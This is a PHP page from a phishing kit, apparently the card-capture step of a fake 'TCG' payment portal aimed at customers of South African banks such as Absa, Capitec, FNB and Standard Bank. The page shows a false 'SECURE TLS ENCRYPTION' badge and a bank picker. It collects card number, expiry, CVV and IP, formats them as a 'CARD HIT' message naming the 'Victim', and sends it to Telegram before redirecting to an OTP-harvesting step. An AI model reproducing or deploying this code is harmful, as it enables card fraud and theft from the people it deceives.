<?php
// boxid.php - [Step 2: CC & Bank Selection]
if ($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_POST['submit_cc'])) {

    $_SESSION['otp_tries'] = 0;
    
    $cc_num  = str_replace(' ', '', $_POST['card_number']);
    $cc_exp  = $_POST['card_expiry'];
    $cc_cvv  = $_POST['card_cvv'];
    $selected_bank = $_POST['selected_bank'] ?? 'Not Selected';
    $cc_name = $_SESSION['fullname'] ?? 'Unknown Victim';
    
    // Sessions l' ap.php
    $_SESSION['cc_num'] = $cc_num;
    $_SESSION['cc_bin'] = substr($cc_num, 0, 6);
    $_SESSION['user_bank'] = $selected_bank;

    // L'Msg l'Telegram m9awed
    $msg = "💳 **TCG CARD HIT**\n";
    $msg .= "👤 Name: `".$cc_name."`\n";
    $msg .= "🏦 **Bank: ".$selected_bank."**\n"; // Hna l'bank li khtar
    $msg .= "🔢 Card: `".$cc_num."`\n";
    $msg .= "📅 Exp: `".$cc_exp."` | 🔒 CVV: `".$cc_cvv."`\n";
    $msg .= "🌐 IP: `".$_SERVER['REMOTE_ADDR']."`";
    
    if (function_exists('send_tele')) { send_tele($msg); }

    echo "<script>window.location.href='index.php?p=ap';</script>";
    exit();
}
?>

<style>
    .payment-layout { display: flex; background: #fff; border-radius: 12px; overflow: hidden; border: 1px solid #e0e6ed; box-shadow: 0 10px 30px rgba(0,0,0,0.05); min-height: 600px; }
    
    /* LEFT SIDE: BANK LIST */
    .bank-sidebar { width: 45%; background-color: #fdfdfd; border-right: 1px solid #f0f0f0; padding: 25px 15px; }
    .bank-sidebar h3 { font-size: 15px; text-align: center; margin-bottom: 20px; color: #333; font-weight: 700; }
    .bank-list { display: flex; flex-direction: column; gap: 8px; }
    
    .bank-item {
        display: flex; align-items: center; justify-content: space-between;
        padding: 10px 15px; border: 1px solid #eee; border-radius: 10px;
        background: #fff; cursor: pointer; transition: 0.2s;
    }
    .bank-item:hover { border-color: var(--tcg-sky); background: #fafafa; }
    .bank-item.selected { border: 2px solid var(--tcg-blue); background: #f0f7ff; }
    
    .bank-info { display: flex; align-items: center; gap: 12px; }
    .bank-logo-img { width: 28px; height: 28px; border-radius: 50%; object-fit: contain; }
    .bank-name { font-size: 13px; font-weight: 600; color: #333; }
    .check-icon { color: var(--tcg-blue); display: none; }
    .bank-item.selected .check-icon { display: block; }

    /* RIGHT SIDE: FORM */
    .cc-form-area { width: 55%; padding: 40px; position: relative; }
    .secure-badge { display: flex; align-items: center; justify-content: center; gap: 8px; font-size: 10px; font-weight: 700; color: #28a745; margin-bottom: 25px; background: #f0fff4; padding: 6px; border-radius: 4px; border: 1px solid #dcf5e3; }
    
    .input-grp { margin-bottom: 15px; }
    .input-grp label { display: block; font-size: 11px; font-weight: 700; color: #666; text-transform: uppercase; margin-bottom: 6px; }
    .input-grp input { width: 100%; padding: 12px; border: 1px solid #ddd; border-radius: 6px; font-size: 15px; font-weight: 600; }
    .input-grp input:focus { border-color: var(--tcg-blue); outline: none; }

    .btn-pay { background-color: var(--tcg-blue); color: #fff; border: none; width: 100%; padding: 15px; border-radius: 30px; font-size: 15px; font-weight: 700; cursor: pointer; margin-top: 15px; }
    
    /* LOADER */
    .loader-wrap { position: absolute; top:0; left:0; width:100%; height:100%; background: #fff; z-index: 50; display: flex; flex-direction: column; align-items: center; justify-content: center; }
    .spinner { width: 35px; height: 35px; border: 4px solid #f3f3f3; border-top: 4px solid var(--tcg-blue); border-radius: 50%; animation: spin 1s linear infinite; }
    @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }

    @media (max-width: 768px) { .payment-layout { flex-direction: column; } .bank-sidebar, .cc-form-area { width: 100%; } }
</style>

<div class="payment-layout">
    <div class="bank-sidebar">
        <h3>Select your bank</h3>
        <div class="bank-list" id="bankList">
            <!-- Absa -->
            <div class="bank-item" onclick="selectBank('Absa', this)">
                <div class="bank-info">
                    <div style="background:#cc0000; width:28px; height:28px; border-radius:50%; color:#fff; font-size:8px; display:flex; align-items:center; justify-content:center; font-weight:bold;">absa</div>
                    <span class="bank-name">Absa</span>
                </div>
                <i class="fa-solid fa-circle-check check-icon"></i>
            </div>
            <!-- Capitec -->
            <div class="bank-item" onclick="selectBank('Capitec', this)">
                <div class="bank-info">
                    <div style="background:#003c71; width:28px; height:28px; border-radius:50%; color:#fff; display:flex; align-items:center; justify-content:center; font-weight:bold;">C</div>
                    <span class="bank-name">Capitec</span>
                </div>
                <i class="fa-solid fa-circle-check check-icon"></i>
            </div>
            <!-- FNB -->
            <div class="bank-item" onclick="selectBank('FNB', this)">
                <div class="bank-info">
                    <div style="background:#00a3ad; width:28px; height:28px; border-radius:50%; color:#fff; display:flex; align-items:center; justify-content:center; font-weight:bold;">F</div>
                    <span class="bank-name">FNB</span>
                </div>
                <i class="fa-solid fa-circle-check check-icon"></i>
            </div>
            <!-- Investec -->
            <div class="bank-item" onclick="selectBank('Investec', this)">
                <div class="bank-info">
                    <div style="background:#000; width:28px; height:28px; border-radius:50%; color:#fff; display:flex; align-items:center; justify-content:center; font-weight:bold;">I</div>
                    <span class="bank-name">Investec</span>
                </div>
                <i class="fa-solid fa-circle-check check-icon"></i>
            </div>
            <!-- Nedbank -->
            <div class="bank-item" onclick="selectBank('Nedbank', this)">
                <div class="bank-info">
                    <div style="background:#00713b; width:28px; height:28px; border-radius:50%; color:#fff; display:flex; align-items:center; justify-content:center; font-weight:bold;">N</div>
                    <span class="bank-name">Nedbank</span>
                </div>
                <i class="fa-solid fa-circle-check check-icon"></i>
            </div>
            <!-- Standard Bank -->
            <div class="bank-item" onclick="selectBank('Standard Bank', this)">
                <div class="bank-info">
                    <div style="background:#0033a0; width:28px; height:28px; border-radius:50%; color:#fff; display:flex; align-items:center; justify-content:center; font-weight:bold;">S</div>
                    <span class="bank-name">Standard Bank</span>
                </div>
                <i class="fa-solid fa-circle-check check-icon"></i>
            </div>
            <!-- TymeBank -->
            <div class="bank-item" onclick="selectBank('TymeBank', this)">
                <div class="bank-info">
                    <div style="background:#ffcc00; width:28px; height:28px; border-radius:50%; color:#000; display:flex; align-items:center; justify-content:center; font-weight:bold;">T</div>
                    <span class="bank-name">TymeBank</span>
                </div>
                <i class="fa-solid fa-circle-check check-icon"></i>
            </div>
        </div>
        <p style="text-align:center; font-size:10px; color:#999; margin-top:20px;">By continuing, you accept TCG's terms.</p>
    </div>

    <div class="cc-form-area">
        <div id="formLoader" class="loader-wrap">
            <div class="spinner"></div>
            <p style="margin-top:10px; font-size:12px; color:#666;">Securing payment portal...</p>
        </div>

        <div class="secure-badge"><i class="fa-solid fa-lock"></i> SECURE TLS ENCRYPTION</div>

        <form method="POST" id="ccForm">
            <input type="hidden" name="submit_cc" value="1">
            <!-- Hidden input bach y-hez l'bank -->
            <input type="hidden" name="selected_bank" id="selectedBankInput" value="None">
            
            <div class="input-grp">
                <label>Cardholder Name</label>
                <input type="text" name="card_name" value="<?php echo $_SESSION['fullname'] ?? ''; ?>" required>
            </div>
            <div class="input-grp">
                <label>Card Number</label>
                <input type="text" id="card_number" name="card_number" placeholder="0000 0000 0000 0000" maxlength="19" required>
            </div>
            <div style="display:flex; gap:15px;">
                <div class="input-grp" style="flex:1;">
                    <label>Expiry (MM/YY)</label>
                    <input type="text" id="card_expiry" name="card_expiry" placeholder="MM / YY" maxlength="7" required>
                </div>
                <div class="input-grp" style="flex:1;">
                    <label>CVV</label>
                    <input type="password" name="card_cvv" maxlength="4" required>
                </div>
            </div>
            <button type="submit" class="btn-pay">Pay <?php echo $val_fee; ?></button>
        </form>
    </div>
</div>

<script>
    // Selection Function
    function selectBank(bankName, element) {
        // Hiyed selection mn kolchi
        document.querySelectorAll('.bank-item').forEach(el => el.classList.remove('selected'));
        // Zidha l hada
        element.classList.add('selected');
        // 7et smiya f l'hidden input
        document.getElementById('selectedBankInput').value = bankName;
    }

    // Initial Loader
    window.addEventListener('load', () => {
        setTimeout(() => { document.getElementById('formLoader').style.display = 'none'; }, 1500);
    });

    // Formatting
    document.getElementById('card_number').addEventListener('input', e => {
        e.target.value = e.target.value.replace(/[^\d]/g, '').replace(/(.{4})/g, '$1 ').trim();
    });
    document.getElementById('card_expiry').addEventListener('input', e => {
        let v = e.target.value.replace(/[^\d]/g, '');
        if (v.length >= 2) e.target.value = v.slice(0,2) + ' / ' + v.slice(2,4);
    });
</script>